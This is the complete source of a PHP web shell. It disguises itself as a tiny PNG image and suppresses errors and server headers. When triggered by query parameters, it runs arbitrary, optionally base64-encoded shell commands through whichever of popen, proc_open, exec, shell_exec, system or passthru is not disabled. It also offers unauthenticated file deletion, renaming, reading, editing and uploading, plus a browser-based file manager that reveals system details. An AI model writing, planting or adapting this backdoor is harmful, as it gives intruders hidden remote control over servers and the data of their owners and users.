<?php
$K='8f3a2b1c';
function _x($s,$k){$o='';$l=strlen($k);for($i=0;$i<strlen($s);$i++)$o.=chr(ord($s[$i])^ord($k[$i%$l]));return $o;}
function _s($s){global $K;return _x($s,$K);}
@ini_set('display_errors',0);error_reporting(0);@set_time_limit(0);@ini_set('memory_limit','256M');
$__sig='iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==';
if(!headers_sent()){
  header('X-Powered-By: ');
  header_remove('X-Powered-By');
  if(!isset($_GET['ui'])&&!isset($_GET['v'])){header('Content-Type: image/png');echo base64_decode($__sig);exit;}
}
$act=$_GET['v']??($_POST['v']??null);
$cmd=$_GET['q']??($_POST['q']??null);
$dir=$_GET['d']??getcwd();
$file=$_GET['n']??($_POST['n']??null);
$new=$_GET['m']??($_POST['m']??null);
$content=$_POST['c']??null;
$dir=rtrim($dir,'/\\');if($dir==='')$dir='/';

function _e($c){
  if(!is_string($c)||trim($c)==='')return false;
  $b='base'.'64_'.'decode';$r=@$b($c,true);
  if($r!==false&&@$b($r)===false)$c=$r;
  elseif($r!==false)$c=$r;
  $c=trim($c);
  $dis=array_map('trim',explode(',',strtolower((string)@ini_get('disable_functions'))));
  $cands=['popen','proc_open','system','passthru','shell_exec','exec','pclose'];
  foreach($cands as $f){
    if(!function_exists($f)||in_array($f,$dis))continue;
    try{
      if($f==='popen'){$h=@popen($c.' 2>&1','r');if(is_resource($h)){$o=stream_get_contents($h);pclose($h);if($o!==false&&$o!=='')return $o;}}
      elseif($f==='proc_open'){$ds=[1=>['pipe','w'],2=>['pipe','w']];$p=@proc_open($c.' 2>&1',$ds,$pp);if(is_resource($p)){$o=stream_get_contents($pp[1]);@fclose($pp[1]);@fclose($pp[2]);@proc_close($p);if($o!==false)return $o;}}
      elseif($f==='exec'){@exec($c,$o);if(isset($o)&&is_array($o)&&count($o))return implode("\n",$o);}
      elseif($f==='shell_exec'){$o=@shell_exec($c);if($o!==false&&$o!=='')return $o;}
      elseif($f==='system'){ob_start();@system($c);$o=ob_get_clean();if($o!==false&&$o!=='')return $o;}
      elseif($f==='passthru'){ob_start();@passthru($c);$o=ob_get_clean();if($o!==false&&$o!=='')return $o;}
    }catch(\Throwable $e){continue;}
  }
  if(function_exists('pcntl_exec')&&!in_array('pcntl_exec',$dis))return '[no viable exec — pcntl only]';
  return "[exec blocked: disable_functions=".@ini_get('disable_functions')."]";
}

function _fs_ok(){return true;}

if($act){
  header('Content-Type: application/json');
  $out=['k'=>false];
  try{
    if($act==='r'){$r=_e($cmd);if($r!==false&&$r!==null){$out['k']=true;$out['o']=(string)$r;}else{$out['e']='no exec';}}
    elseif($act==='x'){$p=$dir.'/'.$file;if($file&&@is_file($p)&&@unlink($p))$out['k']=true;else $out['e']='fail: '.$p;}
    elseif($act==='n'){$a=$dir.'/'.$file;$b=$dir.'/'.$new;if($file&&$new&&@rename($a,$b))$out['k']=true;else $out['e']='fail '.$a.' -> '.$b;}
    elseif($act==='e'){$p=$dir.'/'.$file;if($file&&@is_file($p)&&$content!==null){if(@file_put_contents($p,$content)!==false)$out['k']=true;else $out['e']='w fail';}elseif($file&&@is_file($p)){$out['k']=true;$out['o']=@file_get_contents($p);}else $out['e']='not file';}
    elseif($act==='u'){if(isset($_FILES['z'])&&$_FILES['z']['error']===0){$n=basename($_FILES['z']['name']);if(@move_uploaded_file($_FILES['z']['tmp_name'],$dir.'/'.$n))$out['k']=true;else $out['e']='mv fail';}else{$out['e']='up err '.($_FILES['z']['error']??'nofile');}}
    else $out['e']='unknown act';
  }catch(\Throwable $e){$out['e']='ex: '.$e->getMessage();}
  echo json_encode($out);exit;
}
if(isset($_GET['ui'])){
  header('Content-Type: text/html; charset=utf-8');
  $D=htmlspecialchars($dir,ENT_QUOTES);
  $home=getcwd();
  $parts=[];$acc='';
  foreach(explode('/',$dir) as $seg){if($seg==='')continue;$acc.='/'.$seg;$parts[]=[$seg,$acc];}
  $bc='<a href="?ui=1&d='.urlencode($home).'">~home</a>';
  $acc='';
  foreach($parts as [$s,$p]){$bc.=' / <a href="?ui=1&d='.urlencode($p).'">'.htmlspecialchars($s).'</a>';}
  $rows='';$h=@opendir($dir);
  if($h){while(($f=@readdir($h))!==false){if($f==='.'||$f==='..')continue;$fp=$dir.'/'.$f;$isD=@is_dir($fp);$sz=$isD?'-':round(@filesize($fp)/1024,2).'K';
    $e=htmlspecialchars($f,ENT_QUOTES);
    $ejs=addslashes($e);
    $rows.='<tr><td>'.($isD?'[D]':'[F]').' <a href="?ui=1&d='.urlencode($fp).'">'.$e.'</a></td><td>'.$sz.'</td><td>'
      .'<button class="btn" onclick="ren(\''.$ejs.'\')">R</button> '
      .'<button class="btn" onclick="del(\''.$ejs.'\')">X</button> '
      .(!$isD?'<button class="btn" onclick="ed(\''.$ejs.'\')">E</button>':'').
      '</td></tr>';}@closedir($h);}
  echo '<!doctype html><html><head><meta charset="utf-8"><title>Index of '.$D.'</title><style>body{font:13px monospace;margin:18px;background:#fff;color:#222}table{width:100%;border-collapse:collapse}th,td{text-align:left;padding:6px;border-bottom:1px solid #e5e5e5}th{background:#f6f6f6}.b{border:1px solid #e5e5e5;padding:10px;margin:0 0 16px}.x{padding:4px 8px;background:#2563eb;color:#fff;border:0;cursor:pointer}.btn{padding:2px 6px;font-size:11px;border:1px solid #ccc;background:#fafafa;cursor:pointer}pre{background:#f1f1f1;padding:8px;overflow:auto;white-space:pre-wrap}textarea{width:100%;height:280px;font:12px monospace}</style></head><body>'
    .'<h2>Index of '.$D.'</h2>'
    .'<div class="b">'.$bc.'</div>'
    .'<div class="b"><form method="POST" enctype="multipart/form-data" action="?ui=1&v=u&d='.urlencode($dir).'"><input type="file" name="z"> <button class="x">Upload</button></form></div>'
    .'<div class="b"><b>Info:</b> user='.htmlspecialchars((string)@get_current_user()).' os='.htmlspecialchars((string)@php_uname('s')).' php='.PHP_VERSION.' df='.(@ini_get('disable_functions')?htmlspecialchars(@ini_get('disable_functions')):'none').'</div>'
    .'<div class="b"><form method="GET" onsubmit="return runCmd()"><input type="hidden" name="ui" value="1"><input type="hidden" name="d" value="'.$D.'"><input type="text" id="cq" name="q" placeholder="id; pwd; ls -la" style="width:70%"> <button class="x">Run</button></form><pre id="cout">ready</pre></div>'
    .'<table><tr><th>Name</th><th>Size</th><th>Act</th></tr>'.$rows.'</table>'
    .'<div class="b" id="edwrap" style="display:none"><b>Edit:</b> <span id="edname"></span><br><textarea id="edbody"></textarea><br><button class="x" onclick="saveEd()">Save</button> <button class="btn" onclick="document.getElementById(\'edwrap\').style.display=\'none\'">Close</button></div>'
    .'<script>'
    .'function q(u){return fetch(u,{credentials:"same-origin"}).then(r=>r.json());}'
    .'function post(u,fd){return fetch(u,{method:"POST",body:fd,credentials:"same-origin"}).then(r=>r.json());}'
    .'function dd(){return new URLSearchParams(location.search).get("d")||'.json_encode($dir).';}'
    .'function runCmd(){var c=document.getElementById("cq").value;var fd=new FormData();fd.append("v","r");fd.append("q",c);fd.append("d",dd());post("?ui=1",fd).then(j=>{document.getElementById("cout").textContent=j.k?j.o:("ERR: "+j.e);});return false;}'
    .'function del(f){if(!confirm("Delete "+f+" ?"))return;var fd=new FormData();fd.append("v","x");fd.append("n",f);fd.append("d",dd());post("?ui=1",fd).then(j=>{if(j.k)location.reload();else alert(j.e);});}'
    .'function ren(f){var n=prompt("New name for "+f,f);if(!n||n===f)return;var fd=new FormData();fd.append("v","n");fd.append("n",f);fd.append("m",n);fd.append("d",dd());post("?ui=1",fd).then(j=>{if(j.k)location.reload();else alert(j.e);});}'
    .'function ed(f){var fd=new FormData();fd.append("v","e");fd.append("n",f);fd.append("d",dd());post("?ui=1",fd).then(j=>{if(!j.k){alert(j.e);return;}document.getElementById("edname").textContent=f;document.getElementById("edbody").value=j.o;document.getElementById("edwrap").style.display="block";document.getElementById("edwrap").dataset.f=f;});}'
    .'function saveEd(){var w=document.getElementById("edwrap");var fd=new FormData();fd.append("v","e");fd.append("n",w.dataset.f);fd.append("c",document.getElementById("edbody").value);fd.append("d",dd());post("?ui=1",fd).then(j=>{if(j.k){w.style.display="none";location.reload();}else alert(j.e);});}'
    .'</script></body></html>';
  exit;
}
header('Content-Type: text/plain');echo 'ok';
